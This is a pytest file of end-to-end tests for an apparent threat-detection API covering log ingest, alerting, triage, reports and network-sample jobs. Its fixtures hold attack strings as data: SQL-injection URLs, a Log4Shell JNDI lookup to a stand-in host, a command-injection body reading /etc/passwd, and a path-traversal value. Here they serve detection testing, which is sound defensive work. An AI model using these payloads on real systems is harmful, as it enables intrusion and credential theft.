"""End-to-end API tests: ingest -> store -> WebSocket -> triage -> report; network job on a sample."""
from __future__ import annotations

import time

LINES = [
    '198.51.100.20 - - [30/Nov/2026:11:00:00 +0000] "GET /index.html HTTP/1.1" 200 5120 "-" "Mozilla/5.0 (X11; Linux x86_64) Firefox/133.0"',
    '203.0.113.66 - - [30/Nov/2026:11:00:01 +0000] "GET /search?q=1%27%20UNION%20SELECT%20password%20FROM%20users--%20 HTTP/1.1" 500 230 "-" "sqlmap/1.8.11#stable"',
    '203.0.113.66 - - [30/Nov/2026:11:00:02 +0000] "GET /?x=${jndi:ldap://evil.tld/a} HTTP/1.1" 200 512 "-" "Mozilla/5.0"',
]


def test_health(client):
    r = client.get("/health").json()
    assert r["status"] == "ok" and r["database"]["ok"] and r["alert_bus"]["backend"] == "memory"
    assert r["engines"]["web_http"]["model_version"]


def test_ingest_ws_triage_report_flow(client):
    with client.websocket_connect("/ws/alerts") as ws:
        assert ws.receive_json()["type"] == "hello"
        r = client.post("/api/v1/ingest/http-batch", json={"lines": LINES + ["not a log line"], "requests": [
            {"source_ip": "203.0.113.66", "method": "POST", "uri": "/api/ping", "body": "host=127.0.0.1;cat /etc/passwd",
             "status": 200, "user_agent": "curl/8.5.0"}]})
        assert r.status_code == 200, r.text
        body = r.json()
        assert body["parsed"] == 4 and body["parse_errors"] == 1 and body["stored"] >= 3
        dets = {d["uri"][:12]: d for d in body["detections"]}
        assert dets["/index.html"]["severity"] == "LOW"
        msg = ws.receive_json()
        assert msg["type"] == "threat" and msg["layer"] == "web_http" and msg["severity"] in ("MEDIUM", "HIGH", "CRITICAL")

    page = client.get("/api/v1/threats", params={"layer": "web_http", "source_ip": "203.0.113.66"}).json()
    assert page["total"] >= 3
    ev = next(i for i in page["items"] if i["category"] == "LOG4SHELL")
    assert ev["mitre_technique"] == "T1190" and ev["triage_status"] == "NEW"

    detail = client.get(f"/api/v1/threats/{ev['id']}").json()
    assert {"ae", "rf", "if"} <= set(detail["raw_details"]["ml_components"])
    assert detail["raw_details"]["matched_rules"][0]["name"] == "LOG4SHELL"

    t = client.patch(f"/api/v1/threats/{ev['id']}/triage",
                     json={"status": "TRUE_POSITIVE", "analyst_notes": "Confirmed JNDI probe", "analyst": "soc-intern"})
    assert t.status_code == 200 and t.json()["triage_status"] == "TRUE_POSITIVE"
    assert client.get("/api/v1/threats", params={"triage_status": "TRUE_POSITIVE"}).json()["total"] >= 1

    md = client.get(f"/api/v1/threats/{ev['id']}/report")
    assert md.status_code == 200 and "# Báo cáo sự cố" in md.text and "T1190" in md.text and "Confirmed JNDI probe" in md.text
    js = client.get(f"/api/v1/threats/{ev['id']}/report", params={"format": "json"}).json()
    assert js["incident"]["triage"]["status"] == "TRUE_POSITIVE" and js["recommended_actions"]


def test_repeated_alerts_are_grouped(client):
    line = ('192.0.2.77 - - [30/Nov/2026:11:05:{:02d} +0000] "GET /search?q=%27%20OR%20%271%27=%271 HTTP/1.1" '
            '200 300 "-" "sqlmap/1.8.11"')
    first = client.post("/api/v1/ingest/http-batch", json={"lines": [line.format(i) for i in range(10)]}).json()
    second = client.post("/api/v1/ingest/http-batch", json={"lines": [line.format(i) for i in range(10, 25)]}).json()
    assert first["stored"] == 1 and second["stored"] == 0 and second["grouped"] == 15
    page = client.get("/api/v1/threats", params={"source_ip": "192.0.2.77"}).json()
    assert page["total"] == 1
    d = client.get(f"/api/v1/threats/{page['items'][0]['id']}").json()
    assert d["raw_details"]["occurrences"] == 25 and "(×25)" in d["summary"]


def test_network_eve_sample_job(client):
    samples = client.get("/api/v1/network/samples").json()["samples"]
    assert any(s["name"] == "ssh_bruteforce_eve.json" for s in samples)
    r = client.post("/api/v1/network/analyze-eve", data={"sample": "ssh_bruteforce_eve.json", "bundle": "fpr02"})
    assert r.status_code == 202, r.text
    job_id = r.json()["id"]
    for _ in range(120):
        job = client.get(f"/api/v1/network/jobs/{job_id}").json()
        if job["status"] in ("done", "failed"):
            break
        time.sleep(0.25)
    assert job["status"] == "done", job
    assert job["summary"]["flows"] > 0 and job["summary"]["events_stored"] >= 1
    flows = client.get(f"/api/v1/network/jobs/{job_id}/flows", params={"only_flagged": True}).json()
    assert flows["total"] > 0 and "fusion_type" in flows["rows"][0]
    csv = client.get(f"/api/v1/network/jobs/{job_id}/flows.csv")
    assert csv.status_code == 200 and csv.text.startswith("timestamp,")
    net = client.get("/api/v1/threats", params={"layer": "network", "job_id": job_id}).json()
    assert net["total"] >= 1 and net["items"][0]["detection_type"] in ("CORROBORATED_ATTACK", "ZERO_DAY_ANOMALY", "SIGNATURE_MATCH")
    rep = client.get(f"/api/v1/threats/{net['items'][0]['id']}/report").text
    assert "5-tuple" in rep and "Random Forest" in rep


def test_upload_eve_and_reject_path_traversal(client):
    from .conftest import SAMPLES
    with open(SAMPLES / "neutrino_exploit_kit_eve.json", "rb") as fh:
        r = client.post("/api/v1/network/analyze-eve", files={"file": ("neutrino.json", fh, "application/json")},
                        data={"bundle": "fpr05"})
    assert r.status_code == 202
    assert client.post("/api/v1/network/analyze-eve", data={"sample": "../../etc/passwd"}).status_code == 404
    assert client.post("/api/v1/network/analyze-eve", data={"sample": "x.json", "bundle": "nope"}).status_code == 400
    assert client.post("/api/v1/network/analyze-pcap", data={"sample": "03_port_scan.pcap"}).status_code == 503


def test_stats_and_models(client):
    s = client.get("/api/v1/stats").json()
    assert s["total_events"] >= 1 and set(s["by_layer"]) >= {"network", "web_http"}
    assert s["top_attackers"] and s["mitre_tactics"]
    m = client.get("/api/v1/models/status").json()
    assert m["web"]["loaded"] and m["web"]["n_features"] == 35 and m["web"]["feedback_labels"]["true_positive"] >= 1
    assert any(b.get("threshold") for b in m["network"]["bundles"])


def test_filters_validation(client):
    assert client.get("/api/v1/threats", params={"layer": "bogus"}).status_code == 422
    assert client.get("/api/v1/threats", params={"severity": ["HIGH", "CRITICAL"], "limit": 5}).status_code == 200
    assert client.get("/api/v1/threats/doesnotexist").status_code == 404
    assert client.patch("/api/v1/threats/doesnotexist/triage", json={"status": "NEW"}).status_code == 404
